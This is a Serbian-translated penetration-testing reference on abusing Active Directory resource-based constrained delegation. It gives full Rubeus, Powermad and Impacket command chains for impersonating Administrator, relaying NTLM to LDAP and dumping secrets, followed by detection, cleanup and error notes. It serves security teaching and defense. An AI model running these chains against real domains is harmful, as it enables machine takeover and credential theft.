# <span class="translation-source-anchor" id="resource-based-constrained-delegation"></span>Делегација ограничена ресурсима

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basics-of-resource-based-constrained-delegation"></span>Основе делегације ограничене ресурсима

Делегација ограничена ресурсима (RBCD) слична је [ограниченој делегацији](constrained-delegation.md), али је смер поверења обрнут. Код традиционалне ограничене делегације бележи се којим услугама принципал може да делегира; код RBCD-а се на **циљном ресурсу** бележи којим принципалима је дозвољено да се представљају као корисници тог ресурса.<sup>[[12]](#references)</sup>

Атрибут _**msDS-AllowedToActOnBehalfOfOtherIdentity**_ циљног објекта садржи безбедносни дескриптор који идентификује принципале којима је дозвољено да делују у име других идентитета на том ресурсу.

Још једна важна разлика је то што принципал са довољним **дозволама за писање над машинским налогом** (`GenericAll`, `GenericWrite`, `WriteDacl`, `WriteProperty` и слична права) може да постави _**msDS-AllowedToActOnBehalfOfOtherIdentity**_. За конфигурисање традиционалне ограничене делегације обично је потребан привилегованији административни приступ.<sup>[[1]](#references)</sup>

Тачније, измена поставки класичне ограничене делегације обично је условљена правом `SeEnableDelegationPrivilege` на контролеру домена, које обично имају администратори са високим привилегијама. RBCD пребацује одлуку на безбедносни дескриптор циљног објекта, па приступ за писање одговарајућег својства објекта рачунара може бити довољан и без тог корисничког права.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="new-concepts"></span>Нови појмови

Застава **`TrustedToAuthForDelegation`** у атрибуту `userAccountControl` често се описује као предуслов за **S4U2Self**, али то није сасвим тачно.\
Сервисни принципал са SPN-ом може да затражи S4U2Self и без те заставе. Када је постављена застава `TrustedToAuthForDelegation`, враћена сервисна улазница је **прослеђива**; без ње, улазница обично **није прослеђива**.<sup>[[5]](#references)</sup>

Традиционална ограничена делегација одбија **непрослеђиви TGS** у кораку S4U2Proxy. RBCD може да прихвати ту S4U2Self улазницу када безбедносни дескриптор циља овлашћује услугу која подноси захтев.<sup>[[1]](#references)[[2]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="attack-structure"></span>Структура напада

> Ако имате **привилегије еквивалентне дозволи за писање** над **налогом рачунара**, можда можете да стекнете привилеговани приступ тој машини.

Претпоставимо да нападач већ има **привилегије еквивалентне дозволи за писање над објектом рачунара жртве**.

1. Нападач **компромитује** налог са **SPN-ом** или га **креира** („Услуга A“). Подразумевано, аутентификовани корисник домена може да креира до 10 објеката рачунара, што контролише **_MachineAccountQuota_**; објекат рачунара аутоматски обезбеђује употребљиве SPN-ове.
2. Нападач **злоупотребљава своју привилегију WRITE** над рачунаром жртве (Услуга B) како би конфигурисао **делегацију ограничену ресурсима тако да Услуга A може да се представља као било који корисник** на том рачунару жртве (Услуга B).
3. Нападач користи Rubeus за извођење **потпуног S4U напада** (S4U2Self и S4U2Proxy) од Услуге A ка Услузи B за корисника **са привилегованим приступом Услузи B**.
   1. S4U2Self (са компромитованог или креираног SPN налога): затражити **TGS који представља администратора за Услугу A** (непрослеђив).
   2. S4U2Proxy: употребити тај **непрослеђиви TGS** за захтев сервисне улазнице која представља **администратора** на **рачунару жртве**.
   3. Непрослеђива улазница и даље може да функционише у овом RBCD току јер је Услуга A овлашћена у безбедносном дескриптору циљног ресурса.
4. Нападач може да **преузме карту** и **имперсонира** корисника како би остварио **приступ жртвином ServiceB-у**.<sup>[[1]](#references)</sup>

`MachineAccountQuota=0` затвара подразумевани пут за креирање рачунарских налога, али не уклања права уписа над објектом циљног рачунара нити контролу над постојећим налогом. Контролисани обичан корисник без SPN-а понекад се може користити као главни налог за делегирање путем [U2U методе без SPN-а](#spn-less-cross-domain--cross-forest-rbcd), укључујући и случајеве унутар једног домена. За тај пут су и даље потребни делотворно право уписа RBCD-а, контрола над акредитивима корисника који делегира, идентитет који може да се имперсонира и делегира, компатибилно понашање Kerberos шифровања и промена NT хеша која омета налог. Третирајте их као засебне предуслове; празан RBCD атрибут или нулта квота сами по себи не доказују ни успех ни безбедност.

Постојећи RBCD описник може да наведе и **групу** , уместо самог рачунара који делегира. Ако контролишете рачунарски налог са SPN-ом и можете да га додате у ту групу, ново чланство може да обезбеди пут делегирања без промене RBCD атрибута циљног рачунара. Пре него што закључите да пут функционише, проверите ефективну ACL листу за упис чланства групе (укључујући ACE уносе за одбијање), угнежђено чланство и освежавање токена, SID повереника у описнику, ограничења делегирања за имперсонирани налог и SPN циљне услуге.

Да бисте проверили _**MachineAccountQuota**_ домена, можете да употребите:

```bash
Get-DomainObject -Identity "dc=domain,dc=local" -Domain domain.local | select MachineAccountQuota
```

## <span class="translation-source-anchor" id="attack"></span>Napad

### <span class="translation-source-anchor" id="creating-a-computer-object"></span>Креирање рачунарског објекта

Рачунарски објекат у домену можете да креирате помоћу **[powermad](https://github.com/Kevin-Robertson/Powermad):**<sup>[[3]](#references)[[4]](#references)</sup>

```bash
import-module powermad
New-MachineAccount -MachineAccount SERVICEA -Password $(ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose

# Check if created
Get-DomainComputer SERVICEA
```

### <span class="translation-source-anchor" id="configuring-resource-based-constrained-delegation"></span>Конфигурисање делегирања са ограничењем заснованог на ресурсима

**Коришћење PowerShell модула за Active Directory**<sup>[[4]](#references)</sup>

```bash
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount SERVICEA$ #Assign delegation privileges
Get-ADComputer $targetComputer -Properties PrincipalsAllowedToDelegateToAccount #Check that it worked
```

**Коришћење powerview-а**<sup>[[3]](#references)</sup>

```bash
$ComputerSid = Get-DomainComputer FAKECOMPUTER -Properties objectsid | Select -Expand objectsid
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$ComputerSid)"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)
Get-DomainComputer $targetComputer | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}

#Check that it worked
Get-DomainComputer $targetComputer -Properties 'msds-allowedtoactonbehalfofotheridentity'

msds-allowedtoactonbehalfofotheridentity
----------------------------------------
{1, 0, 4, 128...}
```

### <span class="translation-source-anchor" id="performing-a-complete-s4u-attack-windowsrubeus"></span>Извођење потпуног S4U напада (Windows/Rubeus)

Пре свега, креирали смо нови рачунарски објекат са лозинком `123456`, па нам је потребан хеш те лозинке:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local
```

Ово ће приказати RC4 и AES хешеве за тај налог.\
Сада се напад може извести:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<aes256 hash> /aes128:<aes128 hash> /rc4:<rc4 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /domain:domain.local /ptt
```

Можете да генеришете још карата за додатне услуге једним захтевом, користећи параметар `/altservice` програма Rubeus:

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<AES 256 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /altservice:krbtgt,cifs,host,http,winrm,RPCSS,wsman,ldap /domain:domain.local /ptt
```

> [!CAUTION]
> Корисници могу бити означени као **„Налог је осетљив и не може да се делегира.“** Ако је та заставица омогућена, налог не може да се имперсонира путем овог тока делегирања. BloodHound приказује ово својство током анализе.

### <span class="translation-source-anchor" id="linux-tooling-end-to-end-rbcd-with-impacket-2024"></span>Linux алати: RBCD од почетка до краја помоћу Impacket-а (2024+)

Ако радите у Linux окружењу, можете да изведете цео RBCD ланац помоћу званичних алата Impacket-а:<sup>[[6]](#references)[[7]](#references)</sup>

```bash
# 1) Create attacker-controlled machine account (respects MachineAccountQuota)
impacket-addcomputer -computer-name 'FAKE01$' -computer-pass 'P@ss123' -dc-ip 192.168.56.10 'domain.local/jdoe:Summer2025!'

# 2) Grant RBCD on the target computer to FAKE01$
#    -action write appends/sets the security descriptor for msDS-AllowedToActOnBehalfOfOtherIdentity
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -dc-ip 192.168.56.10 -action write 'domain.local/jdoe:Summer2025!'

# 3) Request an impersonation ticket (S4U2Self+S4U2Proxy) for a privileged user against the victim service
impacket-getST -spn cifs/victim.domain.local -impersonate Administrator -dc-ip 192.168.56.10 'domain.local/FAKE01$:P@ss123'

# 4) Use the ticket (ccache) against the target service
export KRB5CCNAME=$(pwd)/Administrator.ccache
# Example: dump local secrets via Kerberos (no NTLM)
impacket-secretsdump -k -no-pass Administrator@victim.domain.local
```

Napomene
- Ако је потписивање LDAP-а или LDAPS обавезно, употребите `impacket-rbcd -use-ldaps ...`.
- Dajte prednost AES ključevima; mnogi savremeni domeni ograničavaju RC4. I Impacket i Rubeus podržavaju tokove koji koriste isključivo AES.
- Impacket može da prepiše `sname` („AnySPN“) za neke alate, ali kad god je moguće pribavite ispravan SPN (npr. CIFS/LDAP/HTTP/HOST/MSSQLSvc).

### <span class="translation-source-anchor" id="reflective-rbcd-for-an-spn-less-kerberos-only-delegator"></span>Reflektivni RBCD za delegatora bez SPN-a koji koristi samo Kerberos

Kompromitovani korisnik sa **`msDS-AllowedToDelegateTo`, ali bez SPN-a ili `TrustedToAuthForDelegation`** ne može da pribavi prosledivu ulaznu kartu potrebnu za [delegiranje ograničeno samo na Kerberos](constrained-delegation.md#protocol-transition-vs-kerberos-only-constrained-delegation) uz uobičajeni S4U2Self.<sup>[[1]](#references)[[18]](#references)</sup> Ako taj korisnik može da upisuje RBCD u **sopstveni** AD objekat, nalog sa SPN-om pod kontrolom napadača može najpre da delegira *na korisnika* .<sup>[[1]](#references)[[18]](#references)</sup> Ovaj RBCD korak obezbeđuje prosledivu kartu za personifikovanog korisnika ka nalogu bez SPN-a, koja postaje ulazni dokaz za drugi S4U2Proxy ka SPN-u na spisku dozvoljene klasične delegacije kompromitovanog naloga.<sup>[[18]](#references)[[19]](#references)</sup>

Za prvi korak bez SPN-a, S4U2Proxy zahtev pomoćnog naloga mora da koristi **U2U**: `enc-tkt-in-skey` nalaže KDC-u da šifruje kartu sesijskim ključem TGT-a delegatora, umesto da traži ključ SPN-a.<sup>[[18]](#references)[[19]](#references)</sup> KDC-u je potreban i RBCD bit u `PA-PAC-OPTIONS`, TGT delegatora i ulazna karta S4U2Self.<sup>[[18]](#references)[[20]](#references)</sup> Autorova grana Impacket alata `getST.py` dodaje opcije `-nospn` i `-tgt` za ovaj zahtev; podrška za `-nospn`/`-tgt` nalazi se u uzvodnom zahtevu za izmenu Impacket-a PR #2324, zato koristite povezanu granu umesto da pretpostavite da standardni `getST.py` podržava taj korak.<sup>[[18]](#references)[[20]](#references)</sup>

Ovaj primer pretpostavlja da je nalog `svc_web` kompromitovan, da može da menja sopstveni RBCD atribut i da mu je dozvoljena delegacija ka `host/dc01.corp.local`. Takođe se pretpostavlja da je moguće napraviti pomoćni nalog sa SPN-om, da je RC4 dozvoljen i da se za izabrani nalog `Administrator` može obaviti delegacija. Zatražite **RC4 TGT** koristeći NT heš kompromitovanog naloga. Pokrenite **prvi** `getST.py` iz autorove grane; pregledajte izlaz alata `describeTicket.py` i unesite odgovarajući **sesijski ključ RC4 TGT-a** u nastavku. Poslednji `getST.py` može biti standardni Impacket. Zahtev za TGT obavite **pre** promene NT heša; ta promena će ometati rad servisnog naloga sve dok mu se lozinka ne resetuje.<sup>[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

```bash
pypykatz crypto nt 'OldPass!'
getTGT.py -hashes ':<CURRENT_NT_HASH>' 'corp.local/svc_web' -dc-ip 10.0.0.10
describeTicket.py svc_web.ccache
addcomputer.py -computer-name 'HELPER$' -computer-pass 'HelperPass!' -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
rbcd.py -delegate-from 'HELPER$' -delegate-to svc_web -action write -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
changepasswd.py 'corp.local/svc_web:OldPass!@10.0.0.10' -newhashes ':<RC4_TGT_SESSION_KEY>'
python3 ./getST.py -u2u -impersonate Administrator -nospn svc_web -tgt svc_web.ccache -dc-ip 10.0.0.10 'corp.local/HELPER$:HelperPass!'
KRB5CCNAME=svc_web.ccache impacket-getST -impersonate Administrator -spn host/dc01.corp.local -additional-ticket 'Administrator@svc_web@CORP.LOCAL.ccache' -k -no-pass -dc-ip 10.0.0.10 'corp.local/svc_web'
```

Za razliku od [RBCD putanje bez SPN-a u nastavku](#spn-less-cross-domain--cross-forest-rbcd), ovaj lanac koristi nalog bez SPN-a kao **RBCD cilj, a zatim kao delegatora klasičnog KCD-a**. I dalje je potreban još jedan nalog pod vašom kontrolom sa SPN-om. Ako je `MachineAccountQuota=0`, umesto novog računara može se koristiti već kontrolisani nalog sa SPN-om; nulta kvota sama po sebi ne sprečava ovu putanju.<sup>[[18]](#references)[[19]](#references)</sup>

## <span class="translation-source-anchor" id="cross-domain--cross-forest-rbcd"></span>RBCD između domena i šuma

Ako kontrolisani **principal koji delegira** pripada **drugom domenu** (ili čak **drugom šumu**) od **računara resursa**, zloupotreba je i dalje **RBCD**, ali tok karata više nije uobičajeni tok unutar jednog domena `S4U2Self -> S4U2Proxy`.

### <span class="translation-source-anchor" id="cross-domain-rbcd-configure-the-foreign-principal-by-sid"></span>RBCD između domena: konfigurisanje stranog principala pomoću SID-a

Kada podešavate `msDS-AllowedToActOnBehalfOfOtherIdentity` iz **drugog domena**, stranu mašinu/korisnika možda **neće biti moguće pronaći po imenu** u LDAP-u ciljnog domena. U tom slučaju podesite unos delegacije pomoću **SID-a** stranog principala umesto njegovog sAMAccountName-a/UPN-a.

Ovo je naročito važno pri prosleđivanju NTLM-a na LDAP pomoću `ntlmrelayx.py`:<sup>[[9]](#references)</sup>

```bash
sudo ntlmrelayx.py -smb2support -t ldap://192.168.90.217 \
  --no-dump --no-da --no-validate-privs \
  --delegate-access \
  --escalate-user S-1-5-21-3104832133-133926542-3798009529-1106 \
  --sid
```

Notes:
- `--sid` govori `ntlmrelayx.py` da tretira `--escalate-user` kao SID, što je neophodno kada je delegirajući nalog iz drugog domena.
- Čak i ako alat ispiše `User not found in LDAP`, upis delegacije i dalje može uspeti jer bezbednosni deskriptor direktno čuva strani SID.

### <span class="translation-source-anchor" id="cross-domain-rbcd-cross-realm-s4u-sequence"></span>RBCD između domena: S4U sekvenca između realma

Kada se strani principal nađe u `msDS-AllowedToActOnBehalfOfOtherIdentity`, funkcionalan tok između domena je sledeći:<sup>[[9]](#references)[[13]](#references)</sup>

1. Preuzmite **TGT** za delegirajući principal iz njegovog domena.
2. Zatražite **referalni TGT** za `krbtgt/<target-domain>`.
3. Zatražite **S4U2Self referal između realma** za lažno predstavljanog korisnika na DC-u ciljnog domena.
4. Zatražite stvarnu kartu **S4U2Self** za tog korisnika nazad u domenu delegatora.
5. Obavite **S4U2Proxy** u domenu delegatora da biste dobili referalnu kartu za ciljni domen.
6. Obavite završni **S4U2Proxy** na DC-u ciljnog domena da biste dobili servisnu kartu za `cifs/host.target`, `host/host.target` itd.

Zato standardni alati za Linux često ne uspevaju kod RBCD-a između domena:<sup>[[9]](#references)</sup>
- **realm** zahteva možda mora da se razlikuje od realma TGT-a koji se koristi u `TGS-REQ`
- lanac zahteva **nezavisne korake S4U2Proxy**, a ne samo `S4U2Self` ili `S4U2Self` praćen jednim `S4U2Proxy`

### <span class="translation-source-anchor" id="cross-domain-rbcd-from-linux"></span>RBCD između domena iz Linuxa

Synacktiv je objavio implementaciju `getST.py` za Impacket koja iz Linuxa ponavlja sekvencu između realma tako što eksplicitno obrađuje dva KDC-a:<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py dev.asgard.local/rbcd_test\$:R[...]5 -k \
  -dc-ip 192.168.90.131 \
  -targetdc 192.168.90.217 \
  -targetdomain asgard.local \
  -impersonate thor_adm \
  -spn cifs/workstation.asgard.local

KRB5CCNAME=thor_adm@cifs_workstation.asgard.local@ASGARD.LOCAL.ccache \
  ./smbclient.py "asgard.local/thor_adm@workstation.asgard.local" \
  -k -no-pass -dc-ip 192.168.90.217
```

U praksi, novi argumenti su:
- `-dc-ip`: DC **delegirajućeg** domena
- `-targetdomain`: domen **računara sa resursom**
- `-targetdc`: DC domena **resursa**

### <span class="translation-source-anchor" id="cross-forest-rbcd-limitations"></span>Ograničenja RBCD-a između šuma

RBCD između šuma ima važno ograničenje: **lažno predstavljani korisnik mora pripadati istom šumu kao delegirajući principal**. Drugim rečima, ako je nalog računara pod vašom kontrolom u `valhalla.local`, a ciljni resurs u `asgard.local`, uglavnom **ne možete** putem RBCD-a lažno predstavljati proizvoljne korisnike iz domena `asgard.local` na tom resursu.<sup>[[9]](#references)</sup>

I dalje se može iskoristiti kada:
- je korisnik iz **delegirajućeg šuma** **lokalni administrator** (ili ima druge privilegije) na hostu sa resursom u drugom šumu
- povereni odnos omogućava neophodan put autentifikacije, a strani SID se prihvata u bezbednosnom deskriptoru ciljnog računara

### <span class="translation-source-anchor" id="cross-forest-rbcd-protocol-quirks"></span>Specifičnosti RBCD-a između šuma

RBCD između šuma nije samo „između domena, uz povereni odnos“. Uočeni tok obuhvata dve specifičnosti koje uobičajeni alati istorijski često previde:<sup>[[9]](#references)</sup>

1. Dodatni zahtev **S4U2Proxy** koji postavlja **`PA-PAC-OPTIONS=branch-aware`**
2. Završna servisna karta koja može biti vraćena pomoću **RC4** , čak i kada su zatraženi drugi tipovi šifrovanja

Praktični tok je sledeći:

1. Preuzmite TGT za delegirajući principal u šumi A.
2. Zatražite **S4U2Self** za korisnika čiji se identitet preuzima u šumi A.
3. Zatražite **S4U2Proxy** u šumi A da biste dobili TGT za upućivanje u šumu B.
4. Pošaljite drugi zahtev **S4U2Proxy** u šumi A **bez** karte S4U2Self kao dodatne karte, ali uz omogućenu opciju `branch-aware`, da biste dobili još jedan TGT za upućivanje u šumu B.
5. Opciono, zatražite uobičajenu servisnu kartu u šumi B za delegirajući principal (ova karta nije neophodna za završnu zloupotrebu).
6. Upotrebite karte za upućivanje iz koraka 3 i 4 da biste u šumi B zatražili završnu kartu **S4U2Proxy** za korisnika iz šume A čiji se identitet preuzima, za ciljni SPN.

### <span class="translation-source-anchor" id="cross-forest-rbcd-from-linux"></span>RBCD između šuma iz Linuxa

Ista grana alata Synacktiv Impacket dodaje prekidač `-forest` za ovu logiku:<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py -spn 'cifs/workstation.asgard.local' \
  -impersonate 'v_thor' \
  -dc-ip VALHALLA.local \
  valhalla.local/'desktop$' \
  -targetdc ASGARD.local \
  -targetdomain asgard.local \
  -aesKey 4[...]f \
  -forest
```

### <span class="translation-source-anchor" id="recursive-multi-domain-rbcd-3-domains"></span>Rekurzivni RBCD za više domena (3+ domena)

U **šumama sa više domena**, i **S4U2Self** i **S4U2Proxy** mogu biti **rekurzivni** , umesto da se zaustave nakon jednog upućivanja:

- **Rekurzivni S4U2Self**: prvi `S4U2Self` šalje se u **domen korisnika čiji se identitet preuzima**, međukoraci kroz nadređene/podređene domene prelaze se pomoću uobičajenih upućivanja `TGS-REQ` za `krbtgt/<REALM>`, a **završni `S4U2Self`** šalje se u **sopstveni domen delegirajućeg principala**.
- To znači da **sam posed TGT-a** za mašinski nalog može biti dovoljan da preuzmete identitet **administratora iz drugog domena u istom šumu** i zatražite `cifs/host`, `host/host`, `wsman/host` itd.
- **Rekurzivni S4U2Proxy** prati lanac poverenja na isti način: međukoraci ponovo koriste prethodnu kartu kao TGT dok zahtevaju sledeće upućivanje`krbtgt/<REALM>`, a samo poslednji korak vraća završnu servisnu kartu.<sup>[[10]](#references)</sup>

Praktičan primer unutar istog šuma:

```bash
KRB5CCNAME=MIN-FRPERSO-01\$.ccache getST.py 'minus.sub.frperso.local/MIN-FRPERSO-01$' -k -no-pass \
  -impersonate Administrator@frperso.local -self \
  -altservice cifs/min-frperso-01.minus.sub.frperso.local

KRB5CCNAME=Administrator@frperso.local@cifs_min-frperso-01.minus.sub.frperso.local@MINUS.SUB.FRPERSO.LOCAL.ccache \
  smbclient.py frperso.local/Administrator@min-frperso-01.minus.sub.frperso.local -k -no-pass
```

### <span class="translation-source-anchor" id="spn-less-cross-domain--cross-forest-rbcd"></span>RBCD između domena/šuma bez SPN-a

Ako je **delegirajući principal korisnik bez SPN-a**, poslednji rekurzivni `S4U2Self` ne uspeva uz grešku **`KDC_ERR_S_PRINCIPAL_UNKNOWN`**. Zaobilazno rešenje je da **ponovite samo završni korak kao `S4U2Self+U2U`**.<sup>[[10]](#references)</sup>

Ukratko o lancu zloupotrebe:

1. Autentifikujte se pomoću **NT heša** kako bi se KDC usmerio ka **RC4-HMAC (etype 23)**.
2. Najpre zatražite **`-self -u2u`** i sačuvajte tu ulaznicu odvojeno od kasnijeg proxy koraka.
3. Izdvojite **ključ sesije TGT-a** pomoću `describeTicket.py`.
4. Zamenite korisnikov **NT heš** tim **ključem sesije** pomoću `changepasswd.py -newhashes <session_key>`.
5. Ponovo upotrebite ulaznicu `S4U2Self+U2U` kao **`-additional-ticket`** u zasebnom zahtevu **`-proxy`** .

```bash
getST.py sub.frperso.local/Administrator -hashes ':<nthash>' \
  -impersonate Administrator@frperso.local -self -u2u
describeTicket.py Administrator.ccache
changepasswd.py sub.frperso.local/Administrator@sub-frperso-01.sub.frperso.local \
  -hashes ':<nthash>' -newhashes <tgt_session_key>
KRB5CCNAME=Administrator.ccache getST.py sub.frperso.local/Administrator -k -no-pass \
  -impersonate Administrator@frperso.local -proxy -proxydomain frpublic.local \
  -spn cifs/frpublic-01.frpublic.local -additional-ticket '<u2u_ticket.ccache>'
```

Operativna ograničenja:

- Kada je **prvi pouzdani hop već u drugoj šumi**, prednost dajte algoritmu **koji uzima u obzir grane** (`getST.py ... -forest`) da bi se podudaralo s izvornim ponašanjem Windowsa. Ako se do strane šume stiže tek **kasnije** u lancu, rekurzivni tok koji ne uzima u obzir grane možda će i dalje raditi.<sup>[[9]](#references)</sup>
- Na novijim DC-ovima **Windows Server 2022/2025** , prinudno korišćenje RC4 može da ne uspe uz grešku **`KDC_ERR_ETYPE_NOSUPP`** zbog zastarevanja RC4; zbog toga **RBCD bez SPN-a može biti nemoguć** , iako klasični RBCD zasnovan na SPN-u i dalje radi uz AES.<sup>[[15]](#references)</sup>
- Pokrenite **`S4U2Self+U2U` pre promene korisnikovog heša/lozinke**: `SamrChangePasswordUser` **ne** preračunava AES ključeve Kerberos naloga, pa promena lozinke unapred može da poremeti kasnije zahteve za ulaznicama.<sup>[[14]](#references)</sup>
- Nalog koji se lažno predstavlja i dalje mora da **dozvoljava delegiranje**: **Protected Users** i nalozi sa oznakom **`NOT_DELEGATED`** / **„Nalog je osetljiv i ne može da se delegira“** blokiraju ovaj lanac.

## <span class="translation-source-anchor" id="detection--hardening-notes"></span>Napomene o otkrivanju / učvršćivanju bezbednosti

- RBCD putanje između domena/šuma obično se i dalje stvaraju putem **zloupotrebe ACL-ova** ili **prosleđivanja ka LDAP-u**. Na DC-ovima primenite **LDAP potpisivanje** i **povezivanje LDAP kanala** da biste prekinuli uobičajene načine uspostavljanja.
- Proverite ko može da upisuje u `msDS-AllowedToActOnBehalfOfOtherIdentity` na računarskim objektima i razrešite sačuvane SID-ove, uključujući **strane bezbednosne principe**.
- U okruženjima sa mnogo poverenja proverite **selektivnu autentifikaciju**, **filtriranje SID-ova** i da li korisnici iz stranog šuma imaju **prava lokalnog administratora** na računarima koji hostuju resurse.

### <span class="translation-source-anchor" id="accessing"></span>Pristupanje

Poslednja komandna linija će izvršiti **kompletan S4U napad i ubaciti TGS** od Administratora na računar žrtve u **memoriju**.\
U ovom primeru zatražena je TGS ulaznica za uslugu **CIFS** od Administratora, tako da ćete moći da pristupite deljenom resursu **C$**:

```bash
ls \\victim.domain.local\C$
```

### <span class="translation-source-anchor" id="abuse-different-service-tickets"></span>Zloupotreba različitih servisnih ulaznica

Saznajte više o [**dostupnim servisnim ulaznicama ovde**](silver-ticket.md#available-services).

## <span class="translation-source-anchor" id="enumerating-auditing-and-cleanup"></span>Popis, revizija i čišćenje

### <span class="translation-source-anchor" id="enumerate-computers-with-rbcd-configured"></span>Popis računara sa konfigurisanim RBCD-om

PowerShell (dekodiranje SD-a radi razrešavanja SID-ova):

```powershell
# List all computers with msDS-AllowedToActOnBehalfOfOtherIdentity set and resolve principals
Import-Module ActiveDirectory
Get-ADComputer -Filter * -Properties msDS-AllowedToActOnBehalfOfOtherIdentity |
  Where-Object { $_."msDS-AllowedToActOnBehalfOfOtherIdentity" } |
  ForEach-Object {
    $raw = $_."msDS-AllowedToActOnBehalfOfOtherIdentity"
    $sd  = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList $raw, 0
    $sd.DiscretionaryAcl | ForEach-Object {
      $sid  = $_.SecurityIdentifier
      try { $name = $sid.Translate([System.Security.Principal.NTAccount]) } catch { $name = $sid.Value }
      [PSCustomObject]@{ Computer=$_.ObjectDN; Principal=$name; SID=$sid.Value; Rights=$_.AccessMask }
    }
  }
```

Impacket (čitanje ili pražnjenje jednom komandom):

```bash
# Read who can delegate to VICTIM
impacket-rbcd -delegate-to 'VICTIM$' -action read 'domain.local/jdoe:Summer2025!'
```

### <span class="translation-source-anchor" id="cleanup--reset-rbcd"></span>Čišćenje / resetovanje RBCD-a

- PowerShell (brisanje atributa):

```powershell
Set-ADComputer $targetComputer -Clear 'msDS-AllowedToActOnBehalfOfOtherIdentity'
# Or using the friendly property
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount $null
```

- Impacket:

```bash
# Remove a specific principal from the SD
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -action remove 'domain.local/jdoe:Summer2025!'
# Or flush the whole list
impacket-rbcd -delegate-to 'VICTIM$' -action flush 'domain.local/jdoe:Summer2025!'
```

## <span class="translation-source-anchor" id="kerberos-errors"></span>Kerberos greške

- **`KDC_ERR_ETYPE_NOTSUPP`**: To znači da je Kerberos podešen tako da ne koristi DES ni RC4, a vi prosleđujete samo RC4 heš. Prosledite Rubeus-u barem AES256 heš (ili mu jednostavno prosledite RC4, AES128 i AES256 heševe). Primer: `[Rubeus.Program]::MainString("s4u /user:FAKECOMPUTER /aes256:CC648CF0F809EE1AA25C52E963AC0487E87AC32B1F71ACC5304C73BF566268DA /aes128:5FC3D06ED6E8EA2C9BB9CC301EA37AD4 /rc4:EF266C6B963C0BB683941032008AD47F /impersonateuser:Administrator /msdsspn:CIFS/M3DC.M3C.LOCAL /ptt".split())`
- **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** tokom `-self` za običnog korisnika: delegirajući principal verovatno **nema SPN**. Ponovite **poslednji korak** kao **`S4U2Self+U2U`** , umesto kao običan `S4U2Self`.<sup>[[10]](#references)</sup>
- **`KDC_ERR_ETYPE_NOSUPP`** tokom **RBCD-a bez SPN-a**: noviji DC-ovi mogu odbiti forsirani put **RC4-HMAC** koji zahteva trik sa `S4U2Self+U2U` i zamenom ključa sesije. Umesto toga, pokušajte klasičnim RBCD putem **zasnovanim na SPN-u** , uz AES.<sup>[[10]](#references)[[15]](#references)</sup>
- **`KRB_AP_ERR_SKEW`**: To znači da se vreme na trenutnom računaru razlikuje od vremena na DC-u i da Kerberos ne radi ispravno.
- **`preauth_failed`**: To znači da navedeno korisničko ime i heševi ne funkcionišu za prijavu. Možda ste zaboravili da stavite znak „$” u korisničko ime prilikom generisanja heševa (`.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local`)
- **`KDC_ERR_BADOPTION`** tokom S4U2Proxy: Proverite ograničenja delegiranja naloga čiji se identitet lažno predstavlja, zastavicu forwardable na dokaznom tiketu i da li klasični KCD ili RBCD deskriptor cilja odobrava ovaj korak. Ovo je **greška KDC-a u vezi sa pravilima delegiranja**, a ne provera da li je ciljna usluga pokrenuta ili da li korisnik ima pristup na nivou aplikacije. Neregistrovani ciljni SPN obično umesto toga izaziva grešku **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** .<sup>[[21]](#references)[[22]](#references)</sup>

## <span class="translation-source-anchor" id="notes-relays-and-alternatives"></span>Napomene, releji i alternative

- RBCD SD možete da upišete i preko AD Web Services (ADWS) ako je LDAP filtriran. Pogledajte:


{{#ref}}
adws-enumeration.md
{{#endref}}

- Lanci Kerberos releja često se završavaju RBCD-om kako bi se lokalni SYSTEM dobio u jednom koraku. Pogledajte praktične primere od početka do kraja:


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

- Ako su LDAP potpisivanje/vezivanje kanala **onemogućeni** i možete da kreirate mašinski nalog, alati kao što je **KrbRelayUp** mogu da proslede prinudno izazvanu Kerberos autentifikaciju ka LDAP-u i postave `msDS-AllowedToActOnBehalfOfOtherIdentity` za vaš mašinski nalog na objektu ciljnog računara, a zatim odmah, putem S4U-a sa računara van mreže, da se lažno predstavljaju kao **Administrator** .<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Махање псом: Злоупотреба делегирања ограниченог ресурсима за напад на Active Directory](https://eladshamir.com/2019/01/28/Wagging-the-Dog.html)
- [2] [Још једна реч о делегирању – harmj0y](https://blog.harmj0y.net/redteaming/another-word-on-delegation/)
- [3] [Kerberos делегирање ограничено ресурсима: преузимање контроле над рачунарским објектом](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/resource-based-constrained-delegation-ad-computer-object-take-over-and-privilged-code-execution#modifying-target-computers-ad-object)
